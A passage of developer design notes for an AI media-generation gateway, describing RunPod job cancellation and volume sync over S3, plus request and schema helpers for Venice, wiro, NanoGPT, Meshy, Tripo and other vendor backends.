job (the orphan ends by its own ttl). Once the id is known, every give-up path (poll
grace, `max_wait`, the queue cap, three 4xx, a cancelled task) sends `/cancel` first;
only a confirmed end — `CANCELLED`, a terminal `/status`, a 404 — sets
`runpod_settled`, and only a settled job may be re-run elsewhere; otherwise the row says
the job may still be running. A job that `COMPLETED` while being given up is DELIVERED
(`_cancel_settle` returns the status whole): its work is done and paid, and an error
about a success throws it away. The trace is reset per `/run` (`_submit` pops the three
keys) because a request is reused across self-retries — a settled attempt 1 must not
hide a lost answer of attempt 2. A cancelled gateway job cancels its RunPod job in the
`CancelledError` arm of `_execute`; `adapter.cancel(job_id)` uses `_rp_jobs`
(gateway job → `(url, RunPod id)` — the URL because a save may repoint the backend while
the job runs). At startup `jobs.reconcile_orphans` remembers the rows it failed
(`jobs.last_orphans()`) and `main._cancel_orphaned_runpod` cancels each one whose meta
names a `runpod_job_id` — on the endpoint the row names (`runpod_endpoint`, written with
the id by `ctx.note_job_meta`, best effort), not the backend's current url — and records
`runpod_cancelled_at_restart`; the console shows an unconfirmed one in bold.

`run_op` runs volume fetch/link jobs through the same submission, polling and
cancellation lifecycle. It persists the writer job id through `on_id` before polling
and cancels if saving fails; `job_status` supports restart recovery. An injected live
account key backs an empty backend key, with the RunPod URL guard before requests.

**Delivery.** The worker (`ops/runpod/handler.py`) runs the prompt on the in-container
ComfyUI and returns `outputs` plus a `manifest` `{<type>/<subfolder>/<file>: {b64, size,
sha256} | null}` of every file the outputs name and each requested sibling extension
(`deliver.sibling_exts`, derived by `_sibling_exts` from `output_ext`/globs/cases). The
adapter's `fetch` reads the manifest instead of `/view` (absent → 404, so
`_fetch_outputs`/`_fetch_by_cases` behave unchanged), verifies size and sha256 (damage is
a raise, never a smaller delivery), and the worker refuses past `OUT_MAX_B64` (7 MB —
`/run` results cap at 10 MB). M1 therefore delivers images and small files; 3D and video
need the bucket upload of a later milestone. The job meta carries `runpod_job_id`,
`delay_ms` (queue + cold start), `execution_ms`, `worker_version` and, with
`cost_per_hour`, `cost_est_usd` — execution only, a LOWER bound (boot, model load and the
endpoint's idle timeout bill too; `cost_basis` says so). `admin._runpod_table` renders it.

**Discovery never runs a job** (that costs money). `discover()` reads `/health` (workers,
queue) and the REST endpoint record (`workersMax`, GPUs, `allowedCudaVersions`);
`workersMax 0` — RunPod's silent scale-down after 7 idle days — is DOWN with that cause,
401/403 name the key. Models, LoRAs and node types come from the **probe snapshot**: the
console's Probe button (`POST /ui/backends/runpod-probe` → `main.runpod_probe`) submits
one `op: info` job (a cold start — also the real-GPU smoke test of a new image) and
stores `{at, worker_version, endpoint, object_info_gz, models}` in the bulk setting
`runpod_probe` (per backend NAME; `store._BULK_SETTINGS`, never in `get_settings()`). A
record whose `endpoint` is not this backend's endpoint id is IGNORED (a changed url or a
reused name describes another image). `RunpodAdapter` keeps `object_info_full`, which
`admin._object_info` answers the mapping editor's widgets from — the endpoint has no
`/object_info` of its own — and `adopt_state`/`adopt_discovery`/`adopt_probe` keep the
snapshot, the running jobs and a probe finished on a replaced instance across a save
(a copied `running` probe state would stay `running` for good and the tab live forever;
`_settled_probe`). `/health` and the Backends tab carry `runpod` (idle/running workers,
queue, max workers, probe state).

**Fences.** A name shared by a `comfyui` and a `runpod` backend is refused
on Save (`admin.backend_save`) and warned for config (`main.gen_name_clashes` /
`_warn_gen_name_clashes`): backends are keyed `(name, type)` but a workflow candidate
names its backend by NAME, so `_gen_backend_for` would pick whichever comes first and
local work could run — and bill — on RunPod. Tests: `test_gen_build.py`,
`test_runpod_adapter.py`, `test_runpod_worker.py`.

### RunPod volume sync (rpvolume / s3vol)

**Objects and wiring.** A network volume is its own store object, referenced by the
`volume` field of any number of RunPod backends. `runpod_volumes` maps names matching
`[a-z0-9-]{1,40}` to `{datacenter, size_gb, max_size_gb}`: start size 10…4000 GB,
ceiling from the start size through 4000 GB. The name is the identity (no rename);
the RunPod name is `aihub-<name>`, and DC cannot change after creation. Config start
size and persisted, possibly grown size are separate; volumes only grow.

`rpvolume.py` owns REST calls to `https://rest.runpod.io/v1` and one
`VolumeController` per volume, with every dependency injected through `VolumeDeps`.
`ensure_volume` owns adoption/creation, `resume` settles saved writers, and
`run_forever` drives planning/transfers; `view` and alias readiness/status do no I/O.
Neither it nor `s3vol.py` imports `main`, `hostctl`, `adapters` or `store`.
`main.sync_volume_controllers` follows the bulk setting, keeps the last good config
on store read errors, updates growth ceilings on edits and retains removed controllers
while fetch or multipart records remain. `runpod_volume_state` contains identity/DC,
actual size, missing-list count, saved fetch job and multipart ids, URL fallbacks and
reasons, blocked paths and cumulative sync cost/time. State saves read-modify-write
on the event loop without an await; new volume, job and upload ids are saved before
the next await, so a restart cannot buy a second volume or start a second writer.
Neither bulk setting enters `get_settings()`.

The account key (`runpod`) and S3 credentials (`runpod_s3`, encrypted as `<access
id>:<secret>`, exactly one colon and no whitespace) are provider-token kinds, not
hosting providers. They never enter rendered views, logs, argv or job inputs. The
account key also backs an empty backend `api_key` through the adapter's injected
callable. Fetch/status/cancel resolve the live adapter; fetch accepts a transfer
budget override and otherwise uses the backend max wait; volume faults use backend
`volume:<name>` and source `volume`.

**S3.** `s3vol.py` uses stdlib SigV4 and an injected httpx client, with no new
dependency. The endpoint is `https://s3api-<dc lower>.runpod.io`, bucket is the
volume id, path-style `/<volume id>/<key>`, and signing region is the lower-case DC
id. Raw path segments and query fields share encoders with the request URL; paths
are encoded once without normalizing model names. Every request signs its payload
hash; payloads of at least 1 MiB are hashed in a worker thread so multipart signing
cannot stall requests. Namespace-tolerant XML readers preserve continuation tokens,
upload ids and errors; ListV2 follows every page so keys past 1000 are not silently
lost. Missing reads return `None`, missing deletes/aborts count as done. Completion
has a 900-second timeout (other requests 60 seconds), and error XML is checked even
under HTTP 200. Authentication has a distinct `S3AuthError`; puts and multipart
parts refuse buffers of 500,000,000 bytes or more.

**Plan round and money.** The controller merges alias needs across enabled
referencing backends through the shared, pure `modelsync.plan()`. It reads
`models/`, `hf-cache/` and `.gw-modelsync.json` over S3; `.gw-part` leftovers stay
outside the planning index but count toward used bytes and appear as selectable
cleanup rows on the card. Manifest links override listing sizes. An unreadable
manifest warns and becomes empty: its files are unknown, never automatically
deleted. No referencing backend means idle, with nothing pruned. Needs and the
change signature's store reads run in a worker thread.

Missing bytes count only non-link fetch entries that are neither blocked nor already
present at the planned size in the current destination. Unknown sizes count zero
until a URL HEAD supplies a size or a completed job is verified by S3 HEAD. When
used bytes plus missing bytes exceed 95% of provisioned capacity, only
manifest-owned prune candidates may be removed, with manifest updates after each
delete. Unknown files still consume space. If that is insufficient, growth targets
`ceil((used + missing) * 1.10 / 10**9)` GB, capped by `max_size_gb`; aliases whose
remaining needs cannot fit are blocked with “needs X GB, limit Y GB”. Deleting files
does not lower the bill: provisioned GB cost $0.07/GB/month. Growth logs old/new GB
and monthly cost through `note_fault(kind, detail)`.

Creation first lists volumes and adopts a matching `aihub-<name>` in the right DC,
including after a lost create answer; an absent volume has no id to validate yet. A
saved id is gone only after two successful lists without it. Recreation requires
explicit Sync now and confirmation that a new empty volume will be billed. Growth,
volume deletion and S3 cleanup require an id in a fresh list with matching name/DC.
Growth never shrinks or exceeds the ceiling. Volume deletion refuses every backend
reference (including disabled backends, checked again after the list awaits) and
pending writers. Deleting a never-created volume or one confirmed gone from two
lists removes its config and saved state without a REST DELETE.

**Volume transfers.** URL catalog / HF-auto files use a fetch job; other files use a
LAN stream. Fetch batches preserve plan order, normally at most `20 * 10**9` bytes
and 50 files, one job per volume. `JOB_BYTES` bounds a batch, not a file: a larger
file goes alone and its `.gw-part` can resume across jobs. Catalog-only files with
unknown size try a capacity-checked Content-Length from a URL HEAD. HEAD failures
(including 4xx/405) and absent lengths mean unknown size, cached for ten minutes;
successful sizes are cached by URL until Sync now. An unknown-size item goes alone
with `size: null`; the worker starts from zero and checks the response length and
optional hash. With neither an announced length nor a hash it refuses publication;
the verified S3 HEAD size becomes the manifest size. The gateway HF token goes
only on this size HEAD to
`huggingface.co`, its subdomains or `hf.co`; httpx strips it on a cross-origin CDN
redirect. Worker downloads instead use endpoint-env `HF_TOKEN`, never job input.

Jobs use the first enabled referencing backend sorted by name; without one, URL
files wait for an endpoint. Fetch job ids, endpoint/backend, items including alias
ownership, and `budget_s` are saved before polling. Downloads use `max(600,
min(4*3600, total_bytes / 20e6 + 300))` seconds, or four hours for an unknown-size
item, passed through main to `run_op`. Every successful item needs an independent S3
HEAD before acquiring manifest ownership. Only an explicit per-item `ok: false`
consumes an attempt. Three item failures or a worker `final:` error record a LAN
fallback; without a share copy the path is blocked and a fault recorded. Job-level
failure, missing results or failed S3 verification clears the settled job and backs
off with a visible problem; it does not sacrifice every URL in a batch. A job with
no item results first salvages each final path through S3 HEAD (expected size, or
any present size for a size-less item), recording source `url` and an empty hash.
Consecutive job-level failures persist in `job_failures`; three pause URL jobs
until Sync now, while LAN streams continue. Per-item results reset the counter.
The last reason is scrubbed of URLs and credentials and clipped to 200 characters;
both top-level RunPod errors and poll exceptions retain the worker mount diagnosis.
Execution cost is `execution_ms / 3.6e6 * cost_per_hour`, accumulated in `sync_cost_usd`.

One LAN stream runs per volume, using the shared LanSource hash slot (transfer hash
has priority). Files below `PART_SIZE = 128 * 1024 * 1024` use a single put; others
save the multipart id before streaming `cat_argv(path, 0)` into 128 MiB parts. (Each
part reaches the socket in 1 MiB slices, `s3vol._slices`.) Byte
count, subprocess exit and sha256 must match the share hash before completion; an
independent HEAD must match before manifest ownership. Failure aborts the upload; a
second failure blocks with “share file changing?”. A hash mismatch evicts the share
hash cache, and LAN chunks of at least 1 MiB are hashed off the event loop. A lost
completion answer counts as success only if HEAD has the right size, otherwise abort
and retry next round.

Fetch and LAN paths are reserved so there is never a second writer; pruning and
Delete unknown skip all reserved paths. A lost `/run` answer without a saved id
holds its paths for the job budget plus the backend queue allowance (default 300 s)
plus 60 s: the unseen job may still write. Only ReadTimeout, ReadError,
RemoteProtocolError, cancellation, or the unreadable-job-id RuntimeError creates
this hold; definite pre-submit failures do not. Holds persist in `state["ghost"]`
and survive restart; expired holds are dropped. Cleanup protects a `.gw-part`
whenever its final path is held by a fetch, ghost, LAN stream or multipart upload.
Link jobs wait for their blobs and use the same saved job lifecycle. Worker
fetch/link ops run before ComfyUI readiness and refuse an unmounted `/runpod-volume`
with a job-level error before any per-item work. Fetch accepts HTTPS only, resumes
sized `.gw-part` downloads, checks size/hash before `os.replace`, and rejects
absolute, `..`, NUL, over-512-char or out-of-root paths per item. Resolved paths stay within `models/` or
`hf-cache/`; link targets must resolve within `/runpod-volume/hf-cache/`. Worker HF
credentials are sent only to HF hosts and kept off redirects. `info` reports mounted
volume bytes. Existing final files at the expected size (any size for size-less
items) return `skipped: true` without downloading or hashing: publication already
verified them. Every announced Content-Length (200) or Content-Range span (206)
must match received bytes; short reads retain sized parts but remove size-less
parts. A wrong range offset or a resumed 416 gets one fresh request from zero;
a 416 without a prefix is final. Partial bytes count as used space and subtract
from the same file's remaining growth need in both planning and URL HEAD checks.
Malformed `runpod_volume_state` refuses console deletion before any mutation.

**Resume and gate.** Boot settles a saved fetch/link job by polling or confirmed
cancel before another writer, allowing the saved budget (four hours for old records)
plus 300 s queue time and 60 s margin before cancellation, then aborts saved and
listed multipart leftovers under both model roots. An unconfirmed cancel keeps the
gate closed. Shutdown preserves unsettled records. Expired RunPod results release
the saved writer with a logged and visible “result lost … files are re-checked”
warning; execution cost cannot be recovered from an expired response. The
five-second loop replans on alias/backend/config, LAN-generation or catalog changes,
explicit Sync now, or every ten minutes. It survives any round exception, including
a FAILED job's `RuntimeError`, with 30–600-second backoff; auth failures pause until
credentials change.

Each tick transfers one LAN file, one fetch batch or one link job. A completed unit
recomputes the plan and readiness purely over the cached needs/source/URLs and the
updated destination/manifest, without S3 listing or manifest GET. Waiting ticks do
no replanning or store writes; space checks save only changed blocks. The next tick
checks the change signature before starting another unit.

Sync now releases transfer blocks, URL attempts/fallbacks and LAN failure counts,
and evicts failed LAN hashes and URL HEAD sizes, while preserving held paths and
capacity decisions. A plan-present file or manifest link clears its persisted block.
Readiness excludes aliases touching remaining blocks. The routing snapshot is
swapped at the end of a good plan or completed transfer unit; transient S3/REST
errors keep the last good snapshot, while a gone or foreign volume clears it.
`modelsync_gate` checks cached readiness and status without I/O: configured volume
without controller/plan is not ready and returns an explanatory 503; blank `volume`
retains ungated M1 behavior. RunPod ids participate in the shared ComfyUI alias
needs/signature helpers. Console snapshots omit catalog and job-item URLs.

**Console.** Since backends v2 phase 5b a volume shows in the tab of the RunPod facet
that uses it (`_runpod_volume_block`: the card, live, and its form under
`data-live-skip` with hidden `bid`, so every volume action comes back to that tab —
`_vol_back`; no volume → the create form); a volume no backend uses is named above the
backend table and opens alone (`?vol=<name>`). Removing a facet never deletes or
changes its volume. Cached cards,
checklist, referencing-backend links, sync table/source badges, transfer progress,
fetch id, provisioned/used size, monthly cost and cumulative sync cost. The editor
shows the configured start size, read-only once created; the ceiling may never fall
below the grown size. A not-yet-created volume says so, no plan means no empty sync
table, and the Backends tab polls only for off/syncing volumes or active
transfers/jobs. Remaining files waiting on an offline LAN, missing endpoint or
blocks show phase `waiting`; their cached tables and unknown/partial cleanup remain
visible. Sync now, Delete unknown (checked paths plus confirmation) and Delete
volume (typed name, no references) are POST actions. Cards share `_host_sync` with a
volume action prefix and field name. Unknown cleanup refreshes ownership and plan
before deletion. Refused saves preserve typed input with 400; `volume_field_refusal`
validates the backend volume reference before writing, and the select renders in
every pane state. Cards/rows carry `data-k`, with no new script. Separate API/S3
secret forms show presence only: blank keeps, clear removes; S3 id and secret are
joined on POST. Endpoint/template provisioning and setting the worker's HF_TOKEN
remain operator work until M2b.

Tests (each guards a silent failure):

- `tests/test_s3vol.py`: AWS signatures/raw Unicode encoding, XML readers, three-page ListV2, multipart/ETags, HTTP-200 errors, auth, timeouts, size boundaries, secret-free URLs and payload hashing off the event loop.
- `tests/test_rpvolume.py`: adoption/gone/ownership money guards, pressure-only prune and capped growth, atomic cached readiness, HEAD ownership, batch splitting, fallbacks, multipart failures, writer reservations, persisted ghost holds, resume budgets/alias ownership, partial cleanup, retry resets, job-level versus item failures, HEAD caching/unknown sizes, one-unit readiness, current-byte growth accounting, backoff/auth pauses and shutdown.
- `tests/test_rpvolume_main.py`: controller reconciliation, state persistence, live adapter/secrets wiring, routing gate, reference validation, transfer budget overrides and confirmed-gone deletion guards.
- `tests/test_rpvolume_ui.py`: volume forms/cards, start versus grown size, reference links, recreation billing confirms, actions, secret presence, waiting-page polling, partial cleanup rows and backend fields in every pane.
- `tests/test_runpod_worker.py` (`FetchOps`): path/link escape refusal, resumable downloads, hash-before-rename, HF token from env only, unknown-size verification, unmounted-operation refusal and mounted-volume info.
- `tests/test_runpod_adapter.py` (`VolumeOps`): save-before-poll/cancel-on-save-failure, job-status recovery, account-key fallback and RunPod URL guard.

### `arliai.py`

Pure SDNext text-to-image request and public-field helpers, no I/O or main/adapters
imports. Account-specific checkpoint names remain free text, never a fabricated
enum/default. Client sampling controls override alias defaults but cannot change
`sd_model_checkpoint` or enable batches. The public schema exposes one control per
setting (`cfg`, `sampler`); native names still work through the API and take precedence
when explicitly supplied. This avoids a Playground's untouched native default
overwriting the short-name control the user changed. Alias form numbers are finite
and whole where required; invalid saves re-render as typed without changing the store.
`test_arliai.py` and `test_arliai_console.py` guard pins, pixel boundaries,
image decoding, uncertain submits, form persistence and unsupported input refusal.

### `venice.py`

Pure native Venice schemas/request helpers; no HTTP, main or adapters imports.
It uses the same dynamic candidate/public-fields/options seam as NanoGPT, with
endpoints for images, edits, upscale, background removal, video, music,
voice conversion, speech and transcription. Background removal is a documented
fixed operation with its own explicit operation ID and no upstream model field.
Music entries advertised as voice-changer are separated from ordinary music.
Catalog choices, bounds and required references drive preflight and the console;
native seconds, format/variant controls, structured references and model pins are
preserved. Unsupported masks, controls, credential/queue overrides, non-finite
values and invalid input combinations are refused before billing.

### `wiro.py`

Pure wiro.ai helpers; no HTTP, main or adapters imports. `tool_metadata` turns one
`Tool/List` row into `(owner/project, endpoint, metadata)` by its categories (first
match: realtime → skip, speech-to-text → asr, text-to-speech → `speech` (NOT `tts`:
main's text side reads the catalog key `tts`, and a paid media catalog there became
LLM-routable — review 2026-11-10), music/voice →
audio, any video → video, any image → image, everything else — llm, chat,
captioning — skipped). Ids come from the CLEAN slugs (`slugproject` may contain
spaces). **Public names are the gateway's, not wiro's** (`_public_names`): camelCase
ids become snake_case (`aspectRatio` → `aspect_ratio`, `inputImage2` →
`input_image_2`, end-frame spellings → `input_image_last`). The Playground keeps
uploads and carries values per NAME across model switches — with wiro's ids every
image loaded on Venice (`input_image`) was lost on the switch (2026-11-11). Names that
would collide (incl. an expanded slot) keep wiro's ids; the live Tool/List had none.
Params and `options_json` also accept wiro's ids (`_to_vendor`, public name wins);
upload slots have one spelling, since main drops unpublished image keys anyway.
The wire always carries wiro's ids. Parameter items drive `public_fields` (file items
whose id names an image are image slots, expanded `name, name_2 … name_N` by
`maxinputlenght`; other file items are uploads) and `build_request`: client > alias
`options_json` > `_vendor_default`.
**Vendor defaults are sent only for controls** (select, number, float, checkbox,
multiselect, and a REQUIRED `text` whose default is a number like seed `"0"` — an
optional seed sent on every run pinned every result to it) and verbatim —
wiro's catalog spells some outside their own options (`"English"` vs `en`, `["vocal"]`,
checkbox `"--use_pe"`), and validating them refused every run of those models.
**File defaults are wiro SAMPLE URLs and prose defaults sample prompts**: sending
either generated from the vendor's samples instead of the request, so they never go
out and a required one is a 400. Blank client values are "not set" (main always
passes `prompt`/`negative_prompt`); `negative_prompt` is `negativePrompt`'s public
name and falls back onto a `negative` control.
`_openai_generics`: the OpenAI Images shim passes `size`/`quality`/`style`/… for every
client — `size` maps onto width/height or a matching aspect ratio, `n` onto `samples`,
the rest is dropped (refusing them made Open WebUI a 400 on most models). Image uploads
are named by their bytes (`cloudtask.sniff`), never `.bin`. A `raw` text output (or an
asr task's `debugoutput`) is `state.texts`, filed as `transcript.txt`.
Files go multipart: `fileinput` = file in `{id}` plus an empty `{id}Url`,
combine/multi = the `{id}` field repeated in slot order. `signature_headers`: HMAC
key = KEY, message = SECRET + nonce, hex; the nonce is an integer (seconds×1000 +
a counter) so two calls in one second differ. `parse_task`: only
`task_postprocess_end` / `task_cancel` are terminal (`task_end` comes before
post-processing, `task_error*` are transient); success ⇔ `pexit == "0"`.

### `lulabs.py`

Pure LU Labs helpers. The create catalog's JSON is unpublished, so
`parse_create_catalog` is defensive: a row needs an id and `kind`, rows of other
types/kinds and unsupported ops (lora-train, studio) are skipped, a `tools` block
publishes model-less `removebg`/`upscale`; only a payload with no list at all is an
error (an empty snapshot would hide every model). `image` and `video` each hold two
ops — `op_for` picks edit/animate when an `input_image` is sent — so one model has
one id and the OpenAI edits shim reaches the edit. `validate_request` returns the
job params (op included) and refuses unknown keys, `n` > 1, unpublished durations,
a mask without its image and missing inputs before any upload; `options_json`
cannot set op, model, paths, `max_credits` or `client_request_id`. `sniff` names a
result by its bytes (LU's `/content` redirect says nothing about the type).
Slot names are the gateway's (`input_image`, `input_image_mask`, `input_audio`,
`input_video`; LU's roles only in `SLOT_ROLES`): the Playground keeps uploads per slot
NAME across model switches, and LU's own `source_image`/`audio` lost every image a user
had loaded on Venice (2026-11-11).

### `nanogpt.py`

Pure NanoGPT media request/schema/result helpers, no HTTP or main/adapters imports.
Pinned model IDs are dynamic catalog IDs, not an enum or a fallback model.
`candidate_for` supplies direct catalog candidates without database writes.
`model_metadata` drives schema choices/ranges/defaults and supported upload slots:
live flat `supported_parameters` arrays and documented nested descriptors are both
accepted. Published scalar enums/ranges, output/reference counts and explicit
unsupported inputs are checked before billing; unknown native controls remain
allowed because catalogs are not exhaustive. Structured descriptors such as
MiniMax's LoRA array stay opaque finite JSON via `params` or `options_json`, not
guessed text controls. A media request captures its catalog metadata before its
first worker await and uses that snapshot for validation and request construction,
so a concurrent failed refresh cannot downgrade it to the legacy schema.
OpenAI `size=auto` remains a provider-selected special value even when
the resolution enum omits it. Console model selection derives the task and drops
stashed uploads that the new schema cannot accept.
GET model changes also drop carried enum values and numeric counts outside the new
schema; refused POSTs still render their invalid typed values for correction.
Boolean enum values use lowercase `true`/`false` in HTML controls and GET matching,
so an explicit `false` survives the generate redirect instead of selecting a true default.
Optional common defaults plus a finite JSON object become a model-native request;
explicit client controls win, native guidance/steps beat short aliases, and model
or credential overrides are refused. Image count is integral/positive; video/3D
are one generation per submit. Upload MIME is read from image bytes or the file
extension, then encoded as data URLs in workers; request metadata records byte
counts rather than private base64 data. Single/multiple image controls differ.
Completed tasks missing artifacts and unknown/failed/canceled states are final
errors, never plausible successes. Both documented video envelopes are accepted.
3D result fields come from NanoGPT's published frontend model3d consumer:
`model_urls`, primary/rigged/animated GLB fields, animations, textures and
`model3d_assets`. The 3D fixtures are source-derived contracts with real GLB/OBJ/PNG
bytes, not captures of paid provider responses.

### `meshy.py`

The PURE half of the Meshy.ai backend (`type: meshy`; the HTTP half
is `adapters.MeshyAdapter`): the fixed `input_*` label table → Meshy request body
(`build_request`), the recorded request (`request_summary`, image data → byte size),
task-object parsing (`parse_task` — a SUCCEEDED task missing a requested format
raises, never a silently smaller delivery), the advertised schema (`public_fields`)
and `default_candidate`/`options_of` (admin option defaults, deep-copied — a shallow
copy would hand every alias the same `target_formats` list). No `main`/`adapters`
imports; covered by `test_meshy.py` + `test_meshy_adapter.py` (HTTP stub).
Three `ENDPOINTS`: the two image ones and **`rigging`** (`POST /openapi/v1/rigging`,
5 credits, bipeds) — a different request entirely (`_build_rigging`: the mesh as a
`model_url` data URI + `height_meters` + `name`, none of the image-to-3d options),
so its inputs are FILES, not image slots: `FILES` names them per endpoint
(`rigging: ["input_mesh_path"]`) and `public_fields` is a TRIPLE
`(params, images, files)` — `files` entries carry `{name, required, accept}` and are
what the schema endpoint advertises, what the playground renders as an upload and
what `main._decode_upload_files` checks a Meshy `files` key against (an image
endpoint has none → 400). `glb_data_uri` sniffs the `glTF` magic, so a renamed OBJ
is refused before 5 credits are spent, and `options_of` narrows `target_formats` to
`RIG_FORMATS` (glb/fbx) for the endpoint. `parse_task(task, formats, endpoint,
options)`: `rigging` reads the urls off `task["result"]`
(`rigged_character_<fmt>_url`, `basic_animations.<clip>_<fmt>_url`) instead of
`model_urls`, and `TaskState.downloads` is `[(filename, url)]` — the FILENAME is
decided here (`rigged.glb` vs `model.glb`, `walking`/`running` clips only with the
`animations` option), the adapter just downloads them in order. A missing FORMAT
still raises; a missing CLIP is skipped (a courtesy, not the delivery). A Meshy
alias candidate has no workflow — `cand["meshy"] = {endpoint, options}`; the client
may set only what the label table names (`input_name`, `input_face_num` →
`target_polycount` + `should_remesh`, `input_texture_resolution` px → 2k/4k/8k,
`input_texture_prompt`, `input_pose`; `input_remove_background`/`input_no_fingers`
are accepted and inert), the rest are admin options — the counterpart of a ComfyUI
`fixed` pin. `input_face_num` is advertised WITHOUT a default: `build_request` only
sets a polycount when the client sends one, and that also forces the remesh pass.
`adapters.public_fields(cand)` is the ONE seam schema/playground/shims read for both
candidate kinds, and `adapters.GEN_TYPES` (types whose adapter sets
`serves_generation`) replaces `type == "comfyui"` in `main` wherever "generation
backend" is meant; the GPU-host sites (`/free`, the targeted prompt stop via `adapter.cancel(job_id)`,
restart, watchdog) stay ComfyUI — a cloud task has nothing to interrupt, Meshy
finishes and bills it. A Meshy backend is always `paid` (it bills per task);
discovery = `GET /openapi/v1/balance` (0 → DOWN "no credits", balance + its age and
the rolling gen fail-rate in `/health` + the Backends tab); 402/429 raise
`CloudNoCredits`/`CloudBusy` (ConnectionError subclasses → failover, named by
`_fault_label`). A FAILED task is final UNLESS the vendor blames itself: Meshy's
`task_error.type` is the machine-readable verdict (`invalid_input` = permanent, while
`timeout`/`service_unavailable`/`server_error` are answered "retry the request" in the
docs), so `parse_task` sets `TaskState.retryable` from the TYPE — never from the
message prose — and `_poll` raises `CloudTaskRetryable` (ConnectionError subclass →
`self_retries`, then the next candidate) instead of the final `RuntimeError`. Two
guards keep that narrow: CANCELED is a decision, not a fault, and a task the vendor
already BILLED (`consumed_credits`) is never re-run whatever its type says — a retry
would buy the same mesh twice, the rule the Tripo convert/clip paths follow too.
A retryable failure only actually retries where a backend carries `self_retries` or a
second candidate exists; without either it still ends the job, just named correctly.
Tripo's V3 has no equivalent field, so its failures stay final by design (measured
2026-09-03, job 9cf448115b4b: a Meshy `server_error` at 45 % progress, 0 credits,
ended the job outright). While polling, a 4xx is a verdict about the
TASK (3 in a row → final `RuntimeError` naming the status) while transport errors,
5xx and 429 are about the SERVICE and get `disconnect_grace` seconds (default 30,
same key as ComfyUI) of CONTINUOUS failure before the failover-class error — a
poll-rate 429 must not end a task that is running and already paid for. A
standalone rigging job tags its own meta `rig: "meshy"`, so a rigged delivery is
recognisable by that field; `normalize_delivery`/`validate_delivery` never run for
`meshy` — the
cloud rigs to its own conventions, so the files ship exactly as they arrive.
Since Tripo joined, everything above is ONE half of a two-vendor interface: `meshy.py`
and `tripo.py` export the same names and nothing but those names is read by the
adapter, the console editor and `main` (duck-typed, no ABC — they are modules):
`KIND`/`VENDOR`/`URL` (kind key, display name, the backend form's fixed URL),
`ENDPOINTS`/`RIG_ENDPOINT`/`SUCCESS_STATUS`, `POLL_INTERVAL_DEFAULT`/
`MAX_WAIT_DEFAULT`, `AI_MODELS`/`FORMATS`/`RIG_FORMATS`, `OPTION_DEFAULTS` +
`OPTION_FIELDS` (the console's option FORM as data), `SLOTS`/`FILES`/
`IGNORED_PARAMS`, `endpoint_of`/`options_of`/`default_candidate`/`public_fields`/
`build_request`/`request_summary`/`parse_task`, a `<Kind>Input(RuntimeError)` for
final content errors, and the help texts `BACKEND_HINT`/`ENDPOINT_HINT`.
`parse_task(task, formats, endpoint, options=…)` takes the whole option
block so the signature is identical for both (Meshy reads `options["animations"]`).

### `cloudtask.py`

The pure leaf both cloud modules import (no `main`/`adapters`
imports, no I/O): `TaskState` (status/progress/error/downloads/thumbnail/credits,
`progress` feeds the job view's live bar, plus `riggable`/`rig_type` for a task that answers a QUESTION instead of delivering a
file — Tripo's rig-check), and `parse_options(fields, form, defaults)` +
`field_value_str`, the reader and writer of the `opt__<key>` form the ONE console
editor renders from a module's `OPTION_FIELDS`. `parse_options` never raises on a
form — an unknown value falls back to that key's default, because the module's
`options_of` is the validator of record and runs on every read anyway. `meshy.py`
re-exports `TaskState` from here so `test_meshy.py` stayed unchanged. Covered by
`test_cloudtask.py`.

### `tripo.py`

The PURE half of the Tripo3D backend (`type: tripo`, API **V3**; the
HTTP half is `adapters.TripoAdapter`), declaring the module interface above. The one
structural difference from Meshy: **Tripo takes no inline bytes at all**, so
`build_request` receives `{label: file_token}` where `meshy.build_request` receives
bytes — the adapter `POST`s every image and mesh to `/v3/files` first
(`_collect_inputs` validates slot count and sniffs the magic BEFORE the first upload:
an upload for a request that can never run is litter nobody cleans up). Three
`ENDPOINTS` — `image-to-model`, `multiview-to-model` and **`rig`** (`RIG_ENDPOINT`,
25 credits, `input_mesh_path` as a FILE like Meshy's `rigging`). `rig-check` is
deliberately NOT among them: no alias can be configured on it, the adapter runs it as
a free step of the rig. Multiview needs `input_image_front` plus at least one more
view (Tripo refuses fewer than two) — checked in `_view_inputs` AND in
`_collect_inputs`. Every response is a `{code, data}` envelope, so `_task_body`
unwraps `data` and raises `_TaskVerdict` on a non-zero `code` under HTTP 200 (`_poll`
counts it exactly like a 4xx: three in a row = final), and `_classify_create` reads
**403 + code 2010** as out-of-credits (Tripo has no 402) → `CloudNoCredits`, 429 →
`CloudBusy`, 5xx/transport (uploads included) → `ConnectionError`, anything else
non-2xx or `code != 0` → final `rejected`. `parse_task` is TOTAL over the documented
statuses: one outside `TASK_STATUSES` is terminal with an explaining error rather
than polled to `max_wait` holding the slot (V2 also knew `banned`/`expired`).
One job is SEVERAL tasks — rig-check → the endpoint → one `/models/convert` per extra
format (5 credits) → one `/animations/retarget` per `animations` preset (10 credits) —
and they share ONE `max_wait`: every follow-up poll gets the REMAINDER of the budget
(the backend form says so). Only the NATIVE format is delivered by the primary task
(`model.glb`, or `rigged.<out_format>` = the FIRST ticked deliver format), so
`formats[0]` leads the list; a failed CONVERT fails the job (a requested delivery must
never silently shrink) while a failed or timed-out CLIP is skipped with a warning
(`clip_name`: `preset:walk` → `walk.glb`) — the rigged mesh is finished and paid for.
Once the PRIMARY task is billed, nothing after it may FAIL OVER: a convert failure of
EVERY class (429 → `CloudBusy`, 5xx → `ConnectionError`, `max_wait` → `TimeoutError`,
and the raw `httpx.HTTPError` a create's POST raises — a subclass of NEITHER, but named
literally in `main._GEN_FAILOVER_ERRORS`) is re-raised as a plain `RuntimeError` naming
the format and the paid task id, a CLIP failure of those same classes is skipped with a
warning, and an artifact DOWNLOAD failure (`CloudTaskAdapter.generate`, Meshy included)
becomes the same final `RuntimeError` — otherwise `_run_job` re-runs and re-bills the
whole image-to-model task on the next candidate over a blip on the asset host. Only the
rig-check, which runs BEFORE the paid task, keeps normal failover semantics. A client's
`input_rig_type` is checked (`tripo.check_rig_type`, the same `_rig_types_for` rule)
BEFORE the uploads, so a refused rig job never pushes its mesh.
Meta: `cloud`/`cloud_task_id`/`endpoint`/`ai_model`/`request`/`consumed_credits`
(SUMMED over every task)/`elapsed_ms`, plus `tasks: [{role, task_id, credits}]` (roles
`rig-check`, the endpoint, `convert:<fmt>`, `clip:<preset>`) so the job view can name
every BILLED task, and on the rig endpoint `rig: "tripo"`, `rig_spec` (`mixamo`
default — the Mixamo-compatible bone names Meshy has no answer for) and `rig_type`
(what the rig-check DETECTED, else what was submitted). Two cross-field rules live in
ONE place each so the builder, `options_of` and the advertised schema cannot diverge:
